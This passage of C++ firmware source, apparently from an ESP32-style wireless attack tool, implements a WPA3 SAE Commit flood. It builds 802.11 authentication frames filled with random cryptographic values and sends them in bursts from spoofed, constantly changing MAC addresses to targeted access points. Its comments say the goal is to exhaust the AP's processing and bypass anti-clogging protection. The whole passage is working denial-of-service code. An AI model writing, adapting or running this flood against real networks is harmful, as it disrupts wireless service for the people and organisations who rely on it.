  if (saeCommitFloodTargetIndex >= attackTargetCount) saeCommitFloodTargetIndex = 0;
  
  // SAE Commit frame structure (ECC P-256)
  // Frame Control: Authentication = 0xB0, 0x00
  // Algorithm Number: SAE = 3
  // This is a simplified SAE commit that forces the AP to do expensive crypto
  uint8_t saeCommitFrame[256];
  memset(saeCommitFrame, 0, 256);
  
  // Frame Control: Authentication frame
  saeCommitFrame[0] = 0xB0;
  saeCommitFrame[1] = 0x00;
  
  // Duration
  saeCommitFrame[2] = 0x3A;
  saeCommitFrame[3] = 0x01;
  
  // Destination: AP BSSID
  memcpy(&saeCommitFrame[4], attackTargetBSSIDs[saeCommitFloodTargetIndex], 6);
  
  // Source: Spoofed random client MAC (changes each packet)
  randomMac();
  memcpy(&saeCommitFrame[10], macAddr, 6);
  
  // BSSID: AP BSSID
  memcpy(&saeCommitFrame[16], attackTargetBSSIDs[saeCommitFloodTargetIndex], 6);
  
  // Sequence number (unique per packet)
  saeCommitFrame[22] = (seqNum & 0x0f) << 4;
  saeCommitFrame[23] = (seqNum & 0xff0) >> 4;
  seqNum++;
  if (seqNum > 0xfff) seqNum = 0;
  
  // Authentication Algorithm: SAE (3)
  saeCommitFrame[24] = 0x03;
  saeCommitFrame[25] = 0x00;
  
  // Authentication Transaction Sequence: 1 (Commit)
  saeCommitFrame[26] = 0x01;
  saeCommitFrame[27] = 0x00;
  
  // Status Code: Success
  saeCommitFrame[28] = 0x00;
  saeCommitFrame[29] = 0x00;
  
  // SAE Commit payload starts here
  // Group ID: 19 (ECC P-256) - 2 bytes
  saeCommitFrame[30] = 0x13;  // Group 19
  saeCommitFrame[31] = 0x00;
  
  // Scalar (32 bytes for P-256) - random data forces AP to compute
  for (int i = 0; i < 32; i++) {
    saeCommitFrame[32 + i] = random(256);
  }
  
  // Element (64 bytes for P-256 - uncompressed point)
  // First byte: 0x04 = uncompressed point
  saeCommitFrame[64] = 0x04;
  // X coordinate (32 bytes) + Y coordinate (32 bytes)
  for (int i = 0; i < 64; i++) {
    saeCommitFrame[65 + i] = random(256);
  }
  
  int frameLen = 129;  // Total SAE commit frame length
  
  // Send burst of SAE commits with DIFFERENT spoofed MACs
  // This bypasses anti-clogging because each MAC looks like a new client
  for (int burst = 0; burst < 5; burst++) {
    // Generate new spoofed MAC for each packet
    randomMac();
    memcpy(&saeCommitFrame[10], macAddr, 6);
    
    // Update sequence number
    saeCommitFrame[22] = (seqNum & 0x0f) << 4;
    saeCommitFrame[23] = (seqNum & 0xff0) >> 4;
    seqNum++;
    if (seqNum > 0xfff) seqNum = 0;
    
    // Randomize scalar/element to force unique crypto operations
    for (int i = 0; i < 32; i++) {
      saeCommitFrame[32 + i] = random(256);
    }
    for (int i = 0; i < 64; i++) {
      saeCommitFrame[65 + i] = random(256);
    }
    
    skull::radio::wifiTx80211(WIFI_IF_STA, saeCommitFrame, frameLen);
    saeCommitFloodPacketsSent++;
    delayMicroseconds(1000);  // 1ms between packets in burst
  }
  
  saeCommitFloodTargetIndex++;
  vTaskDelay(1);
}

uint32_t getSAECommitFloodPacketsSent() { return saeCommitFloodPacketsSent; }
uint8_t getSAECommitFloodChannel() { return saeCommitFloodChannel; }

}  // namespace skull
